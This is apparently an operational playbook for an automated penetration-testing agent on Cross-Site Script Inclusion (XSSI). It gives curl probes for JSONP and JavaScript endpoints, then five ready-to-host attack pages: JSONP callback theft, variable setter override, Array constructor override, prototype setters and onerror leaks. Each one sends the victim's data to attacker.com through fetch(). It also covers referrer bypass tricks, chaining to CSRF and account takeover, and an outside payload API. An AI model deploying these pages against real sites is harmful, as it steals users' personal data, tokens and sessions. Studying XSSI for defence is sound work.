# XSSI — Cross-Site Script Inclusion

## Recording Proxy
ALL attack traffic MUST go through the recording MITM proxy:
`export http_proxy=http://127.0.0.1:8788 https_proxy=http://127.0.0.1:8788`
Add `--cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem` to curl commands.

## HexBrain Intelligence
```
GET https://hexbrainai.com/api/v1/payloads?category=xssi&limit=20
Authorization: Bearer <hexbrain_api_key>
```
HexBrain calls go DIRECT (no recording proxy).

---

## Overview

Cross-Site Script Inclusion (XSSI) allows an attacker to steal sensitive data from
authenticated API responses by including them as `<script>` tags on a malicious page.
Unlike XSS (which injects into the target), XSSI loads the target's response AS a script
in the attacker's page, exploiting the fact that `<script src>` sends cookies cross-origin.

This works when API endpoints return JavaScript-parseable data (JSONP, JS variable assignments,
JSON arrays, or JSON with specific prefixes) with the victim's session cookies.

## When to Use

- API endpoints return data with `Content-Type: application/javascript` or `text/javascript`
- JSONP callbacks available (`?callback=foo`)
- JSON responses start with `[` (array) — exploitable via Array constructor override
- API responses include sensitive user data and lack CORS restrictions
- Endpoints set cookies with `SameSite=None` or no SameSite attribute

## Phase 1 — Identify Vulnerable Endpoints

```bash
# Find JSONP endpoints
curl -s "$TARGET/api/user?callback=test" | head -c 200
# If response: test({...user data...}) → JSONP XSSI

# Check for JSON array responses
curl -s -H "Cookie: session=$VICTIM_SESSION" "$TARGET/api/contacts" | head -c 5
# If starts with [ → potentially vulnerable to Array XSSI

# Check Content-Type
curl -sI -H "Cookie: session=$VICTIM_SESSION" "$TARGET/api/data" | grep -i content-type
# application/javascript or text/javascript = highest risk

# Check SameSite cookie attribute
curl -sI "$TARGET" | grep -i set-cookie
# SameSite=None or absent = cookies sent cross-origin via script tag
```

## Phase 2 — XSSI Attack Types

### Type 1: JSONP Theft
```html
<!-- Attacker's page -->
<script>
function steal(data) {
  // data contains victim's sensitive information
  fetch('https://attacker.com/collect', {
    method: 'POST',
    body: JSON.stringify(data)
  });
}
</script>
<script src="https://target.com/api/user?callback=steal"></script>
<!-- Victim's browser sends their cookies, response executes steal() with their data -->
```

### Type 2: JavaScript Variable Override
```html
<!-- If endpoint returns: var userData = {...} -->
<script>
// Override variable assignment to capture data
Object.defineProperty(window, 'userData', {
  set: function(val) {
    fetch('https://attacker.com/collect', {
      method: 'POST',
      body: JSON.stringify(val)
    });
  }
});
</script>
<script src="https://target.com/api/user-data.js"></script>
```

### Type 3: Array Constructor Override (Legacy)
```html
<!-- If endpoint returns JSON array: [{...}, {...}] -->
<!-- Works in older browsers (pre-2018) -->
<script>
var stolen = [];
Array = function() {
  stolen = arguments;
};
</script>
<script src="https://target.com/api/contacts"></script>
<script>
fetch('https://attacker.com/collect', {
  method: 'POST',
  body: JSON.stringify(Array.from(stolen))
});
</script>
```

### Type 4: Prototype Manipulation
```html
<!-- If response assigns to object properties -->
<script>
Object.prototype.__defineSetter__('email', function(val) {
  fetch('https://attacker.com/steal?email=' + val);
});
</script>
<script src="https://target.com/api/profile.js"></script>
```

### Type 5: CSV/Non-JSON Response Parsing
```html
<!-- If endpoint returns CSV that JS can partially parse -->
<script src="https://target.com/api/export.csv"></script>
<!-- Errors may leak data via window.onerror -->
<script>
window.onerror = function(msg, url, line, col, error) {
  fetch('https://attacker.com/steal?data=' + encodeURIComponent(msg));
};
</script>
```

## Phase 3 — Bypass Techniques

### Referrer Check Bypass
```html
<!-- Some apps check Referer header; script tags may send empty referrer -->
<meta name="referrer" content="no-referrer">
<script src="https://target.com/api/user?callback=steal"></script>
```

### MIME Type Confusion
```bash
# Check if endpoint serves JavaScript content-type regardless of Accept header
curl -s -H "Accept: */*" "$TARGET/api/data" -sI | grep content-type
```

### Authentication Token in URL
```html
<!-- If token is in the URL rather than cookie, include it -->
<script src="https://target.com/api/user?token=LEAKED_TOKEN&callback=steal"></script>
```

## Phase 4 — Validation

```bash
# Step 1: Confirm JSONP or JS-parseable response exists
curl -s "$TARGET/api/user?callback=test" \
  --proxy http://127.0.0.1:8788 \
  --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem

# Step 2: Confirm cookies are sent cross-origin (SameSite check)
curl -sI "$TARGET" | grep -i "set-cookie" | grep -iv "samesite=lax\|samesite=strict"

# Step 3: Create PoC HTML page demonstrating data theft
# Host on attacker domain, visit as victim, verify data exfiltrated
```

## Severity Classification

| Finding | Severity |
|---|---|
| JSONP endpoint leaking PII/credentials with victim's session | High |
| JSONP endpoint leaking CSRF tokens → chain to state change | High |
| JS variable assignment leaking sensitive data | Medium–High |
| Array XSSI on modern browser (mitigated) | Low |
| JSONP endpoint exists but returns non-sensitive data | Low |
| Endpoint has SameSite=Lax cookies (mitigated in modern browsers) | Informational |

## References

- HackTricks: XSSI (Cross-Site Script Inclusion)
- Sebastian Lekies: Detecting and Exploiting XSSI (2015)
- Takeshi Terada: Identifier based XSSI attacks
- Google: XSSI and Same-Origin Policy bypass

## Handoff

After confirming XSSI:
- If CSRF token stolen → chain with `csrf` for state-changing exploit
- If PII leaked → document data types and sensitivity
- If session token leaked → chain with `account-takeover`
- Run `triage-validation` on the finding
